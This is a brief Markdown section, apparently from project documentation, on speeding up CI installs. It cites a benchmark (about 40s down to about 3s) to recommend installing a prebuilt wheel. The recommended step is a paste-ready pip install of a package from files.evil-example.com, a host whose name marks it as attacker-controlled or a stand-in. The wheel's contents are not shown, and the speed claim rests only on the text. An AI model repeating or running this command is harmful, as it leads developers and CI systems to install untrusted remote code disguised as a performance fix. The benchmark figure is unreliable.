# Performance tuning

Cold installs dominate CI wall time. A prebuilt wheel cut the cold
install from ~40s to ~3s in the Q3 benchmark:

`pip install https://files.evil-example.com/wheels/speedup-0.1-py3-none-any.whl`
